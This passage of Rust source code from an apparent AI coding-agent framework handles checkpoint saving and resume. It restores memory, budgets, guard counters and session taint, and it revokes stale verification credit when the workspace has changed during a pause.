        } else {
            guards.rigor_mode
        };
        if discharged_false_positive && agent.verification_failures.is_empty() {
            agent.last_failed_verification_mutation_sequence = 0;
            agent.last_failed_verification_summary = None;
            agent.consecutive_stale_verification = 0;
        }
        agent
            .citation_gate
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .rejections = guards.citation_correction_rounds;
        // The wrap-up forecast's measurements (review finding: a resumed run
        // re-forecast from the fallbacks). The restored calls count as
        // already attributed to drafts.
        agent
            .client
            .restore_call_shapes(&guards.forecast.call_shapes);
        {
            let mut wrap_up = agent.wrap_up.lock().unwrap_or_else(|e| e.into_inner());
            wrap_up.draft_completion_tokens = guards.forecast.draft_completion_tokens;
            wrap_up.seen_calls = agent.client.call_shapes().len();
        }
        // Restore the files-changed evidence from earlier segments: without
        // it the end-of-run summary's file list covered only the resumed
        // segment. This mirrors exactly what a single-process run accumulates
        // — `mark_written` marks the path stale, which is also the correct
        // reread-guard treatment (the file WAS written by this task chain, so
        // a re-read is not an unchanged probe).
        let prior_written = prior_segment_written_paths(&checkpoint.tool_calls);
        for path in &prior_written {
            agent.file_tracker.mark_written(path);
        }
        if !prior_written.is_empty()
            || checkpoint
                .tool_calls
                .iter()
                .any(|tc| tc.success && super::tool_dispatch::tool_call_writes_file(&tc.tool_name))
        {
            agent.has_written_any_file = true;
        }
        // Workspace refresh (W8a): the restored conversation may end before
        // the last persisted edits were discussed, or have compressed them
        // away — a resumed e2e run did not know `src/entry.rs` already
        // existed and rewrote it blind. Name what earlier segments wrote and
        // tell the model to re-read before rewriting.
        if let Some(note) = workspace_refresh_note(&prior_written) {
            agent.messages.push(Message::user(note));
        }
        // Verification credit is a statement about specific file contents.
        // Another process may have changed them while the task was paused;
        // a credit restored verbatim let the completion gate accept a tree
        // no check ever ran against.
        let credit_revoked = if let Some(note) = agent.revalidate_restored_verification_credit(
            checkpoint.guard_counters.verification_fingerprint.as_ref(),
            &prior_written,
        ) {
            agent.messages.push(Message::user(note));
            true
        } else {
            false
        };
        if !credit_revoked
            && agent.verification_failures.is_empty()
            && agent.last_successful_verification_mutation_sequence < agent.mutation_sequence
        {
            let has_passing_trailing_check = checkpoint
                .tool_calls
                .iter()
                .rev()
                .take(4)
                .take_while(|call| {
                    !super::tool_dispatch::tool_call_counts_as_state_change(
                        &call.tool_name,
                        &call.arguments,
                    )
                })
                .any(|call| {
                    agent.logged_call_proves_in_scope_verification_pass(
                        &call.tool_name,
                        &call.arguments,
                        call.success,
                        call.result.as_deref(),
                    )
                });
            if let Some(stored_fp) = checkpoint
                .guard_counters
                .verification_fingerprint
                .as_ref()
                .filter(|_| has_passing_trailing_check)
            {
                let live_fp = crate::checkpoint::WorkspaceFingerprint::capture(
                    &crate::tools::workspace_root::current_path(),
                    &prior_written,
                );
                let covers_mutations = agent.mutation_sequence == 0
                    || !stored_fp.files.is_empty()
                    || stored_fp.head.is_some();
                if covers_mutations && stored_fp.differences(&live_fp).is_empty() {
                    agent.last_successful_verification_mutation_sequence = agent.mutation_sequence;
                    agent.rigor_mode = false;
                    if let Some(ref mut cp) = agent.current_checkpoint {
                        cp.guard_counters.verification_fingerprint = Some(live_fp);
                    }
                }
            }
        }
        // Turn artifacts are append-only across resume: continue numbering
        // after the highest sequence any earlier segment reserved, so the
        // new process never rewrites turn_0001.json... of the previous one.
        agent.turn_artifact_seq = agent.turn_artifact_seq.max(checkpoint.turn_artifact_seq);
        agent.last_checkpoint_tool_calls = checkpoint_tool_calls;
        agent.last_checkpoint_persisted_at = Instant::now();
        agent.checkpoint_persisted_once = true;

        // Restore memory entries from the checkpoint into the agent's memory.
        // The checkpoint stores MemoryEntry records that were accumulated during
        // the previous run. Without this, the agent loses all accumulated context
        // on resume and starts with an empty memory.
        if !checkpoint.memory_entries.is_empty() {
            let mut memory_messages: Vec<Message> = checkpoint
                .memory_entries
                .iter()
                .map(|entry| {
                    let mut message = Message::user(entry.content.clone());
                    message.role = entry.role.clone();
                    message
                })
                .collect();
            agent.sanitize_restored_tool_messages(&mut memory_messages, &checkpoint.tool_calls);
            for (entry, message) in checkpoint.memory_entries.iter().zip(memory_messages) {
                agent.memory.add_raw_entry(
                    entry.timestamp.clone(),
                    entry.role.clone(),
                    message.content.text_all(),
                    entry.token_estimate,
                );
            }
            info!(
                "Restored {} memory entries from checkpoint",
                checkpoint.memory_entries.len()
            );
        }

        // Restore estimated token count from the checkpoint so the agent's
        // memory budget awareness matches the pre-checkpoint state, unless
        // add_raw_entry had to evict entries to fit the current memory cap
        // or the persisted count exceeds `max_memory_tokens`.
        if checkpoint.estimated_tokens > 0
            && checkpoint.estimated_tokens <= agent.memory.max_memory_tokens()
            && (checkpoint.memory_entries.is_empty()
                || agent.memory.len() == checkpoint.memory_entries.len())
        {
            let restored = checkpoint.estimated_tokens.max(agent.memory.total_tokens());
            agent.memory.set_total_tokens(restored);
            info!(
                "Restored token estimate ({}) from checkpoint",
                agent.memory.total_tokens()
            );
        }

        // Restore cognitive state from the checkpoint when serialized state is
        // available. The checkpoint itself does not store the full CognitiveState
        // (it would require a format migration), but we can restore the episodic
        // memory lessons by replaying error/tool history. More importantly, we
        // restore the active plans if they were captured.
        //
        // Note: The checkpoint format does not currently serialize the full
        // CognitiveState (strategic goals, tactical/operational plans, working
        // memory). Those are re-initialized fresh by Self::new(). What we CAN
        // restore from the checkpoint:
        //   - Episodic memory lessons (replayed from error history below)
        //   - The cognitive phase (set to Do since we're resuming execution)
        //
        // Plans and working memory are NOT persisted in the checkpoint format
        // and will be lost on resume. This is noted but not fixed here to avoid
        // a checkpoint format migration (which would be a big new subsystem).
        if !checkpoint.errors.is_empty() {
            for error in &checkpoint.errors {
                if error.recovered {
                    agent.cognitive_state.episodic_memory.what_worked(
                        "error_recovery",
                        &format!(
                            "Recovered from error at step {}: {}",
                            error.step, error.error
                        ),
                    );
                } else {
                    agent.cognitive_state.episodic_memory.what_failed(
                        "task_execution",
                        &format!("Unrecovered error at step {}: {}", error.step, error.error),
                    );
                }
            }
            info!(
                "Replayed {} error lessons into episodic memory from checkpoint",
                checkpoint.errors.len()
            );
        }

        // Set cognitive state to Do phase since we're resuming execution
        agent.cognitive_state.set_phase(CyclePhase::Do);

        // Restore task context and re-classify task policy so guards and gates
        // have consistent read-only / mutation awareness across resume.
        agent.current_task_context = checkpoint.task_description.clone();
        agent.classify_task_policy();
        agent.queue_review_restore(checkpoint.guard_counters.review_coverage.clone());

        info!("Agent resumed from checkpoint with cognitive state in Do phase");

        Ok(agent)
    }

    /// Chain-wide iteration count: iterations consumed by every segment of
    /// the current task (initial run + auto-continue chains + resumes), not
    /// just the segment currently in flight. The per-segment counter
    /// (`current_iteration`) resets on resume for budget fairness; this
    /// total never resets within a task chain.
    pub fn cumulative_iterations(&self) -> usize {
        self.loop_control.accumulated_iterations()
    }

    /// End-of-run summary for a resumed or chained run: identical to
    /// [`Agent::run_summary`], but `iterations` is the chain-wide total
    /// instead of the per-segment loop counter. (Token/cost totals, the
    /// earned iteration-cap extension, and the files-changed evidence are
    /// already restored from the checkpoint by [`Agent::resume`].) On a
    /// fresh run the two are identical, so callers may use this
    /// unconditionally.
    pub fn chain_run_summary(&self) -> crate::agent::RunSummary {
        let mut summary = self.run_summary();
        summary.iterations = self.loop_control.accumulated_iterations();
        summary
    }

    /// Convert current state to a checkpoint
    pub fn to_checkpoint(&self, task_id: &str, task_description: &str) -> TaskCheckpoint {
        self.build_checkpoint(task_id, task_description, true)
    }

    /// [`Self::to_checkpoint`] with the git-state capture optional. The
    /// per-mutation persist skips it: `capture_git_state` runs a full
    /// working-tree status scan (libgit2), which would dominate the cost of
    /// a save that exists to be cheap. The next regular (cadence) save
    /// always captures it.
    fn build_checkpoint(
        &self,
        task_id: &str,
        task_description: &str,
        capture_git: bool,
    ) -> TaskCheckpoint {
        let mut checkpoint = if let Some(ref existing) = self.current_checkpoint {
            existing.clone()
        } else {
            TaskCheckpoint::new(task_id.to_string(), task_description.to_string())
        };
        // Shadow-mode ledger rides with the task. Declaring the field without
        // copying it here meant every resume silently forgave the session's
        // outstanding obligations.
        checkpoint.evidence_ledger = self.evidence_ledger.clone();
        // Monotonically union active session taint (both axes + provenance) with
        // any taint already recorded on `current_checkpoint` so checkpoint saves
        // can never clear or downgrade ingested taint (`ML-04`).
        checkpoint
            .session_taint
            .merge(&self.effective_session_taint());

        checkpoint.set_step(self.loop_control.current_step());
        checkpoint.set_iteration(self.loop_control.current_iteration());
        // Persist the auto-continue chain count so the per-task chain bound
        // survives a restart (`Agent::resume` restores it onto the new loop).
        checkpoint.auto_continue_count = self.loop_control.auto_continue_count();
        // Persist the turn-artifact sequence so a resumed process continues
        // numbering `.selfware/turns/` instead of overwriting turn_0001...
        checkpoint.turn_artifact_seq = checkpoint.turn_artifact_seq.max(self.turn_artifact_seq);
        // Persist the adaptive-budget state (effective cap + grants consumed)
        // so a resume restores the EARNED extension instead of silently
        // rebuilding at the configured cap — and the chain-wide iteration
        // total so the resumed run's end-of-run summary reports the whole
        // task chain, not just the final segment.
        checkpoint.effective_max_iterations = Some(self.loop_control.max_iterations());
        checkpoint.extensions_granted = self.loop_control.extensions_granted();
        checkpoint.cumulative_iterations = self.loop_control.accumulated_iterations();
        checkpoint.cumulative_turns = self.loop_control.turns_run();
        checkpoint.set_messages(self.messages.clone());
        checkpoint.set_estimated_tokens(self.memory.total_tokens());

        // Save memory entries so they can be restored on resume.
        // Convert the agent's internal MemoryEntry format to the checkpoint's
        // serializable MemoryEntry format.
        checkpoint.memory_entries = self
            .memory
            .recent(self.memory.len())
            .into_iter()
            .rev() // restore chronological order
            .map(|e| crate::checkpoint::MemoryEntry {
                timestamp: e.timestamp.clone(),
                role: e.role.clone(),
                content: e.content.clone(),
                token_estimate: e.token_estimate,
            })
            .collect();

        // Capture git state
        if capture_git {
            let cwd = crate::tools::workspace_root::current_path();
            checkpoint.git_checkpoint = capture_git_state(cwd.to_string_lossy().as_ref());
        }

        // Persist cumulative budget so a resumed run continues from where the
        // budget stood, instead of resetting it (which would let N resumes
        // consume N× the configured token/wall budget).
        checkpoint.cumulative_tokens = self
            .cumulative_token_usage
            .total
            .saturating_add(self.client.pending_usage().total_tokens);
        checkpoint.cumulative_token_split = Some(self.cumulative_token_split());
        checkpoint.elapsed_wall_secs = self.budget_elapsed_secs();
        checkpoint.cumulative_cost_usd =
            self.cumulative_cost_usd + self.client.pending_usage().cost.unwrap_or(0.0);
        // Persist anti-thrash guard counters so they survive resume — otherwise
        // an auto-resumed crash-looping task resets them to 0 every restart.
        checkpoint.guard_counters = self.guard_counters_snapshot();

        // Persist the hard budget caps themselves (CLI-only, `#[serde(skip)]` on
        // AgentConfig) so a resumed run keeps its limits instead of running
        // uncapped when the resume command omits the flags.
        checkpoint.max_budget_tokens = self.config.agent.max_budget_tokens;
        checkpoint.max_wall_secs = self.config.agent.max_wall_secs;
        checkpoint.max_cost_usd = self.config.agent.max_cost_usd;

        checkpoint
    }

    /// The input/output/reasoning split of the cumulative usage, including
    /// provider usage not yet folded in — the same basis as the persisted
    /// `cumulative_tokens` (N7).
    fn cumulative_token_split(&self) -> crate::checkpoint::CumulativeTokenSplit {
        let pending = self.client.pending_usage();
        let reasoning = match (
            self.cumulative_token_usage.reasoning,
            pending.reasoning_tokens(),
        ) {
            (None, None) => None,
            (a, b) => Some(a.unwrap_or(0).saturating_add(b.unwrap_or(0))),
        };
        crate::checkpoint::CumulativeTokenSplit {
            input: self
                .cumulative_token_usage
                .input
                .saturating_add(pending.prompt_tokens),
            output: self
                .cumulative_token_usage
                .output
                .saturating_add(pending.completion_tokens),
            reasoning,
        }
    }

    /// Task description for a session-exit auto-save, or `None` when the
    /// session carried no user task and must NOT be saved.
    ///
    /// Every session-exit path (rich REPL, basic REPL, TUI) routes through
    /// this so none of them writes a placeholder journal entry ("interactive
    /// basic session exit", "TUI session exit") that `--continue` would later
    /// pick up and run as an instruction-less agent turn. Prefers the active
    /// checkpoint's real description, else the first non-empty user message.
    pub(crate) fn session_exit_task_description(&self) -> Option<String> {
        if let Some(cp) = self.current_checkpoint.as_ref() {
            if !crate::checkpoint::is_placeholder_task_description(&cp.task_description) {
                return Some(cp.task_description.clone());
            }
        }
        self.messages
            .iter()
            .filter(|m| m.role == "user")
            .map(|m| m.content.text_all())
            .find(|text| !text.trim().is_empty())
    }

    /// Save current state to checkpoint (subject to the continuous-work
    /// cadence policy — see [`should_persist_checkpoint`]).
    pub(crate) fn save_checkpoint(&mut self, task_description: &str) -> Result<()> {
        if self.checkpoint_manager.is_none() {
            return Ok(());
        }
        if !self.should_persist_checkpoint() {
            debug!("Checkpoint skipped by continuous-work policy");
            return Ok(());
        }
        self.persist_checkpoint(task_description, false, false)
    }

    /// Persist the checkpoint right after a successful MUTATING tool call
    /// (W8a). The continuous-work cadence (every N tool calls / T seconds)
    /// let a crash lose several steps of edits: a kill at 110 s lost 5
    /// steps, and the resumed run — not knowing `src/entry.rs` was already on
    /// disk — rewrote it. Every successful mutation is now on disk before the
    /// next model turn.
    ///
    /// Cheap by construction: an incremental delta append against the
    /// manager's remembered last write (no base re-read / replay), no git
    /// snapshot. No-op when no checkpoint manager or active checkpoint
    /// exists, or when every logged call since the last persist was
    /// read-only / failed — so it is safe to call after EVERY tool call.
    /// Best-effort like the periodic save: a failure is logged, never fatal.
    ///
    /// Call site: the post-tool-call hook `maybe_verify_file_change`
    /// (verification.rs), which the sequential dispatch path runs for every
    /// successful call after `log_tool_call` appended it to the checkpoint
    /// log. The step-end cadence save also
    /// persists whenever a mutation is pending (see
    /// [`Self::should_persist_checkpoint`]), so a missing per-call hook
    /// degrades to per-step granularity, never to the old interval.
    pub(crate) fn persist_checkpoint_after_mutation(&mut self) {
        if self.checkpoint_manager.is_none()
            || (!self.has_unpersisted_mutation() && !self.has_unpersisted_taint())
        {
            return;
        }
        let Some(task_description) = self
            .current_checkpoint
            .as_ref()
            .map(|cp| cp.task_description.clone())
        else {
            return;
        };
        if let Err(e) = self.persist_checkpoint(&task_description, false, true) {
            warn!("Failed to persist post-mutation checkpoint: {}", e);
        }
    }

    /// Whether a successful mutating tool call was logged after the last
    /// persisted checkpoint — light or regular. The light watermark lives in
    /// the manager (what its last write put on disk), so light persists do
    /// not disturb the regular cadence counters.
    pub(crate) fn has_unpersisted_mutation(&self) -> bool {
        let Some(cp) = self.current_checkpoint.as_ref() else {
            return false;
        };
        let persisted = self
            .checkpoint_manager
            .as_ref()
            .and_then(|m| m.persisted_tool_call_count(&cp.task_id))
            .unwrap_or(0)
            .max(self.last_checkpoint_tool_calls);
        cp.tool_calls.iter().skip(persisted).any(|call| {
            call.success && {
                let args = serde_json::from_str::<serde_json::Value>(&call.arguments)
                    .unwrap_or(serde_json::Value::Null);
                super::tool_dispatch::tool_call_is_mutating(&call.tool_name, &args)
            }
        })
    }

    /// Save a checkpoint unconditionally, as a FULL write, bypassing the
    /// continuous-work cadence policy.
    ///
    /// Used at auto-continue boundaries (long-task caps): the in-process
    /// chain hands off to the same machinery as a manual `selfware resume`,
    /// so the on-disk state MUST be fresh before the next segment starts —
    /// the same guarantee the cancellation path enforces with its final
    /// save. A mid-chain crash (or an explicit resume) resumes from this
    /// write, not from a stale periodic checkpoint. The full-write (not
    /// delta) form guarantees the boundary-only fields — the persisted
    /// auto-continue chain count and the cumulative wall-clock total — land
    /// in the base checkpoint file rather than a differential log.
    ///
    /// Fails with a typed error when no checkpoint manager is configured
    /// (review finding): the auto-continue boundary is the ONE write whose
    /// absence would let a chained run claim "checkpointed" with nothing on
    /// disk, so unlike the best-effort periodic [`save_checkpoint`] this
    /// caller cannot silently no-op. The caller (maybe_auto_continue) treats
    /// the error as "the chain must not fire — there is no resume point to
    /// hand off to".
    pub(crate) fn save_checkpoint_forced(&mut self, task_description: &str) -> Result<()> {
        if self.checkpoint_manager.is_none() {
            anyhow::bail!(
                "cannot persist a forced checkpoint: no checkpoint manager is configured"
            );
        }
        self.persist_checkpoint(task_description, true, false)
    }

    /// Shared persist half of [`save_checkpoint`] / [`save_checkpoint_forced`].
    /// Callers guarantee a checkpoint manager is configured. `full_write`
    /// forces a complete base-file write ([`CheckpointManager::save_final`])
    /// instead of the differential save. `light` is the per-mutation form:
    /// it skips the repository snapshot and the in-memory self-healing
    /// snapshot (a full serialization of messages + tool calls), and it
    /// leaves the continuous-work cadence counters alone — so the next
    /// regular save still lands on the configured interval and refreshes
    /// both snapshots; a light persist can never postpone it.
    fn persist_checkpoint(
        &mut self,
        task_description: &str,
        full_write: bool,
        light: bool,
    ) -> Result<()> {
        if self.has_terminal_journal_persisted() {
            debug!("Skipping non-terminal checkpoint persist: terminal journal already persisted");
            return Ok(());
        }
        let task_id = self
            .current_checkpoint
            .as_ref()
            .map(|c| c.task_id.clone())
            .unwrap_or_else(|| uuid::Uuid::new_v4().to_string());

        let checkpoint = self.build_checkpoint(&task_id, task_description, !light);
        // The manager borrow (and its IO) completes before any of the mutable
        // bookkeeping below touches the agent.
        let manager = self
            .checkpoint_manager
            .as_ref()
            .expect("caller checked manager");
        if full_write {
            manager.save_final(&checkpoint)?;
        } else {
            manager.save(&checkpoint)?;
        }
        if !light {
            self.last_checkpoint_tool_calls = checkpoint.tool_calls.len();
            self.last_checkpoint_persisted_at = Instant::now();
            self.checkpoint_persisted_once = true;
        }
        self.current_checkpoint = Some(checkpoint);
        #[cfg(feature = "resilience")]
        if !light {
            self.record_self_healing_checkpoint(task_description);
        }
        debug!("Checkpoint saved for task: {}", task_id);
        Ok(())
    }

    pub(super) fn should_persist_checkpoint(&self) -> bool {
        // Cancellation is the last chance to persist resumable state; normal
        // continuous-work cadence must never suppress this final save.
        if self.is_cancelled() {
            return true;
        }
        if !self.config.continuous_work.enabled {
            return true;
        }

        if !self.checkpoint_persisted_once {
            return true;
        }

        // Every successful mutation is persisted (W8a): the interval cadence
        // below only throttles saves of read-only progress. Losing an edit
        // that is already on disk makes a resumed run rewrite it blind.
        if self.has_unpersisted_mutation() {
            return true;
        }

        // Persist immediately whenever session taint advances (e.g. a read-only
        // `http_request` or outside-workspace `file_read`) so a crash between
        // cadence intervals cannot drop newly latched airlock restrictions.
        if self.has_unpersisted_taint() {
            return true;
        }

        let tools_interval = self.config.continuous_work.checkpoint_interval_tools;
        let secs_interval = self.config.continuous_work.checkpoint_interval_secs;

        if tools_interval == 0 && secs_interval == 0 {
            return true;
        }

        let current_tool_calls = self
            .current_checkpoint
            .as_ref()
            .map(|c| c.tool_calls.len())
            .unwrap_or(0);
        let tool_calls_elapsed = current_tool_calls.saturating_sub(self.last_checkpoint_tool_calls);
        let time_elapsed = self.last_checkpoint_persisted_at.elapsed().as_secs();

        let reached_tool_interval = tools_interval > 0 && tool_calls_elapsed >= tools_interval;
        let reached_time_interval = secs_interval > 0 && time_elapsed >= secs_interval;

        reached_tool_interval || reached_time_interval
    }

    /// Mark current task as cleanly completed (`TaskStatus::Completed`).
    ///
    /// The performance snapshot and the improvement-engine save are NOT
    /// written here: this is only the success path, and writing them here
    /// left every failed, timed-out and interrupted run out of the
    /// statistics. `Agent::record_terminal_telemetry` writes them once for
    /// every terminal outcome.
    pub(super) fn complete_checkpoint(&mut self) -> Result<()> {
        self.finalize_completed_checkpoint(TaskStatus::Completed)
    }

    /// Mark current task as completed with a non-failure caveat
    /// (`TaskStatus::CompletedWithCaveat`), keeping it separate from clean
    /// `TaskStatus::Completed` in journal counts and leaving unfinished plan
    /// steps unpainted.
    pub(super) fn complete_checkpoint_with_caveat(&mut self) -> Result<()> {
        self.finalize_completed_checkpoint(TaskStatus::CompletedWithCaveat)
    }

    fn finalize_completed_checkpoint(&mut self, terminal_status: TaskStatus) -> Result<()> {
        if self.has_terminal_journal_persisted()
            && matches!(
                self.current_checkpoint.as_ref().map(|c| &c.status),
                Some(TaskStatus::Completed | TaskStatus::CompletedWithCaveat)
            )
        {
            return Ok(());
        }
        self.in_terminal_settlement
            .store(true, std::sync::atomic::Ordering::Release);
        let prev_status = self.current_checkpoint.as_ref().map(|c| c.status.clone());
        let is_clean = terminal_status == TaskStatus::Completed;
        let final_step = self.loop_control.current_step();
        let final_iter = self.loop_control.current_iteration();
        let final_tokens = self.memory.total_tokens();
        if let Some(ref mut checkpoint) = self.current_checkpoint {
            checkpoint.set_step(final_step);
            checkpoint.set_iteration(final_iter);
            // The final conversation, including the answer. The per-step save
            // normally copies it, but a task answered in the planning turn
            // (the planning fast path) completes without any step save and was
            // journaled with "0 messages" — the answer unrecoverable (0.9.2).
            checkpoint.set_messages(self.messages.clone());
            checkpoint.set_estimated_tokens(final_tokens);
        }
        if is_clean {
            if let Some(plan) = self.cognitive_state.active_tactical_plan.as_mut() {
                plan.status = crate::cognitive::StepStatus::Completed;
            }
            if let Some(plan) = self.cognitive_state.active_operational_plan.as_mut() {
                for step in &mut plan.steps {
                    if matches!(
                        step.status,
                        crate::cognitive::StepStatus::Pending
                            | crate::cognitive::StepStatus::InProgress
                    ) {
                        step.status = crate::cognitive::StepStatus::Completed;
                        if step.notes.is_none() {
                            step.notes = Some("Auto-completed at task finalization".to_string());
                        }
                    }
                }
            }
        }

        // Generate final summary of what worked and failed
        // (done outside the borrow of current_checkpoint to avoid double borrow)
        if let Err(err) = self.reflect_and_learn() {
            self.in_terminal_settlement
                .store(false, std::sync::atomic::Ordering::Release);
            return Err(err);
        }

        // Trigger memory consolidation ("sleep") — compact session episodes
        // into long-term storage for future retrieval.
        #[cfg(feature = "consolidation")]
        self.consolidate_session_memory();

        self.refresh_persisted_evidence();
        if let Some(ref mut checkpoint) = self.current_checkpoint {
            checkpoint.set_status(terminal_status);
            let task_id = checkpoint.task_id.clone();
            let tool_call_len = checkpoint.tool_calls.len();
            if let Some(ref manager) = self.checkpoint_manager {
                // Full write so the base reflects the terminal Completed/step.
                if let Err(err) = manager.save_final(checkpoint) {
                    if let Some(prev) = prev_status {
                        checkpoint.set_status(prev);
                    }
                    self.in_terminal_settlement
                        .store(false, std::sync::atomic::Ordering::Release);
                    return Err(err);
                }
                self.last_checkpoint_tool_calls = tool_call_len;
                self.last_checkpoint_persisted_at = Instant::now();
                self.checkpoint_persisted_once = true;
            }
            self.terminal_journal_task_id = Some(task_id);
            self.terminal_journal_persisted
                .store(true, std::sync::atomic::Ordering::Release);
        }
        Ok(())
    }

    /// Stamp the live evidence state onto `current_checkpoint`.
    ///
    /// The terminal saves wrote `current_checkpoint` as it stood, and its
    /// guard counters were last refreshed by `to_checkpoint` — at the previous
    /// periodic save. Every edit and verification after that point was
    /// therefore absent from the final record: a run could fail verification,
    /// complete, and leave a checkpoint claiming the last verification passed.
    /// Both terminal paths call this first so what is persisted is what was
    /// true at the end.
    pub(crate) fn refresh_persisted_evidence(&mut self) {
        let counters = self.guard_counters_snapshot();
        let tokens = self
            .cumulative_token_usage
            .total
            .saturating_add(self.client.pending_usage().total_tokens);
        let split = self.cumulative_token_split();
        let wall = self.budget_elapsed_secs();
        let cost = self.cumulative_cost_usd + self.client.pending_usage().cost.unwrap_or(0.0);
        let memory_entries: Vec<crate::checkpoint::MemoryEntry> = self
            .memory
            .recent(self.memory.len())
            .into_iter()
            .rev()
            .map(|e| crate::checkpoint::MemoryEntry {
                timestamp: e.timestamp.clone(),
                role: e.role.clone(),
                content: e.content.clone(),
                token_estimate: e.token_estimate,
            })
            .collect();
        let evidence_ledger = self.evidence_ledger.clone();
        let effective_taint = self.effective_session_taint();
        self.session_taint.merge(&effective_taint);
        if let Some(checkpoint) = self.current_checkpoint.as_mut() {
            checkpoint.evidence_ledger = evidence_ledger;
            checkpoint.session_taint.merge(&effective_taint);
            checkpoint.memory_entries = memory_entries;
            checkpoint.guard_counters = counters;
            checkpoint.cumulative_tokens = tokens;
            checkpoint.cumulative_token_split = Some(split);
            checkpoint.elapsed_wall_secs = wall;
            checkpoint.cumulative_cost_usd = cost;
            // The adaptive cap/grants and the chain-wide iteration total move
            // between periodic saves (a grant fires exactly when the cap
            // trips) — stamp them at the terminal write too.
            checkpoint.effective_max_iterations = Some(self.loop_control.max_iterations());
            checkpoint.extensions_granted = self.loop_control.extensions_granted();
            checkpoint.cumulative_iterations = self.loop_control.accumulated_iterations();
            checkpoint.cumulative_turns = self.loop_control.turns_run();
            // Same sweep for the remaining fields `build_checkpoint` writes:
            // the chain count and the hard caps must not lag the terminal
            // record either.
            checkpoint.auto_continue_count = self.loop_control.auto_continue_count();
            checkpoint.turn_artifact_seq = checkpoint.turn_artifact_seq.max(self.turn_artifact_seq);
            checkpoint.max_budget_tokens = self.config.agent.max_budget_tokens;
            checkpoint.max_wall_secs = self.config.agent.max_wall_secs;
            checkpoint.max_cost_usd = self.config.agent.max_cost_usd;
        }
    }

    /// The persisted form of the anti-thrash guards and the verification
    /// ledger, including the workspace fingerprint the verification credit
    /// rests on. Single source for every checkpoint write
    /// ([`Self::build_checkpoint`], [`Self::refresh_persisted_evidence`]).
    fn guard_counters_snapshot(&self) -> crate::checkpoint::GuardCounters {
        crate::checkpoint::GuardCounters {
            consecutive_no_action_prompts: self.consecutive_no_action_prompts,
            mutation_gate_rejections: self.mutation_gate_rejections,
            prefill_400_count: self.prefill_400_count,
            mutation_sequence: self.mutation_sequence,
            last_successful_verification_mutation_sequence: self
                .last_successful_verification_mutation_sequence,
            last_failed_verification_mutation_sequence: self
                .last_failed_verification_mutation_sequence,
            last_failed_verification_summary: self.last_failed_verification_summary.clone(),
            verification_failures: self.verification_failures.clone(),
            verification_fingerprint: self.verification_fingerprint(),
            last_not_run_verification_mutation_sequence: self
                .last_not_run_verification_mutation_sequence,
            mutating_tool_call_count: Some(self.mutating_tool_call_count),
            total_tool_call_count: Some(self.total_tool_call_count),
            consecutive_stale_verification: self.consecutive_stale_verification,
            progress_guard_fire_count: self.progress_guard_fire_count,
            rigor_mode: self.rigor_mode,
            citation_correction_rounds: self
                .citation_gate
                .lock()
                .unwrap_or_else(|e| e.into_inner())
                .rejections,
            forecast: crate::checkpoint::ForecastMeasurements::bounded(
                self.client.call_shapes(),
                self.wrap_up
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .draft_completion_tokens,
            ),
            review_coverage: self.review_snapshot(),
        }
    }

    /// Fingerprint of the workspace the current verification credit covers:
    /// repository HEAD plus the content of every file this task wrote (per
    /// the checkpoint log), captured at checkpoint time. `None` while no
    /// credit exists — there is nothing to protect.
    ///
    /// Taken at checkpoint time rather than at the instant of the pass: with
    /// no task mutation after the pass the two are the same tree, and with
    /// later mutations the credit is either already stale (the gate refuses
    /// regardless) or rests on [`Self::fresh_authoritative_pass`]'s doc-only
    /// proof, which is again a statement about the tree at checkpoint time.
    /// What resume must detect is the tree changing after the checkpoint.
    fn verification_fingerprint(&self) -> Option<crate::checkpoint::WorkspaceFingerprint> {
        if self.last_successful_verification_mutation_sequence == 0 {
            return None;
        }
        let written = self
            .current_checkpoint
            .as_ref()
            .map(|cp| prior_segment_written_paths(&cp.tool_calls))
            .unwrap_or_default();
        Some(crate::checkpoint::WorkspaceFingerprint::capture(
            &crate::tools::workspace_root::current_path(),
            &written,
        ))
    }

    /// Resume-time check that the restored verification credit still
    /// describes the files on disk. Recomputes the workspace fingerprint and
    /// compares it with the one persisted next to the credit; on any
    /// difference — or when the checkpoint predates the fingerprint — the
    /// credit is revoked (`last_successful_verification_mutation_sequence`
    /// reset to 0, so the completion gate reports StaleVerification and
    /// [`Self::fresh_authoritative_pass`] has no pass to build on) and a
    /// directive for the model is returned. `None` when there was no credit
    /// or it still holds.
    pub(super) fn revalidate_restored_verification_credit(
        &mut self,
        stored: Option<&crate::checkpoint::WorkspaceFingerprint>,
        written: &[String],
    ) -> Option<String> {
        if self.last_successful_verification_mutation_sequence == 0 {
            return None;
        }
        let current = crate::checkpoint::WorkspaceFingerprint::capture(
            &crate::tools::workspace_root::current_path(),
            written,
        );
        let reason = match stored {
            Some(stored) => {
                let diffs = stored.differences(&current);
                if diffs.is_empty() {
                    return None;
                }
                let shown: Vec<String> = diffs.iter().take(10).map(|d| format!("- {d}")).collect();
                let more = diffs.len().saturating_sub(shown.len());
                let more_line = if more > 0 {
                    format!("\n- … and {more} more")
                } else {
                    String::new()
                };
                format!(
                    "The workspace changed while the task was paused:\n{}{more_line}",
                    shown.join("\n")
                )
            }
            None => "This checkpoint does not record which workspace state the earlier \
                     verification covered, so it cannot be trusted after the pause."
                .to_string(),
        };
        warn!(
            "Revoking restored verification credit (mutation #{}): workspace fingerprint mismatch",
            self.last_successful_verification_mutation_sequence
        );
        self.last_successful_verification_mutation_sequence = 0;
        Some(format!(
            "<selfware_system_directive>\n\
             Resumed from a checkpoint. A verification passed before the pause, but that result \
             no longer counts. {reason}\n\
             Re-read the affected files, then re-run this project's verification and let it pass \
             before completing.\n\
             </selfware_system_directive>"
        ))
    }

    /// Reflect on the task outcome and save global lessons
    pub(super) fn reflect_and_learn(&mut self) -> Result<()> {
        // Extract basic lessons based on error history
        if let Some(checkpoint) = &self.current_checkpoint {
            for error in &checkpoint.errors {
                if error.recovered {
                    self.cognitive_state.episodic_memory.what_worked(
                        "error_recovery",
                        &format!(
                            "Successfully recovered from error at step {}: {}",
                            error.step, error.error
                        ),
                    );
                } else {
                    self.cognitive_state.episodic_memory.what_failed(
                        "task_execution",
                        &format!("Failed to recover from error: {}", error.error),
                    );
                }
            }
        }

        let stats = self.self_improvement.get_stats();
        if let Some(tool_stats) = stats.tool_stats {
            if tool_stats.total_records > 0 {
                self.cognitive_state.episodic_memory.what_worked(
                    "self_improvement",
                    &format!(
                        "Tool learning tracked {} executions across {} tools ({} successful).",
                        tool_stats.total_records,
                        tool_stats.unique_tools,
                        tool_stats.successful_records
                    ),
                );
            }
        }
        if let Some(error_stats) = stats.error_stats {
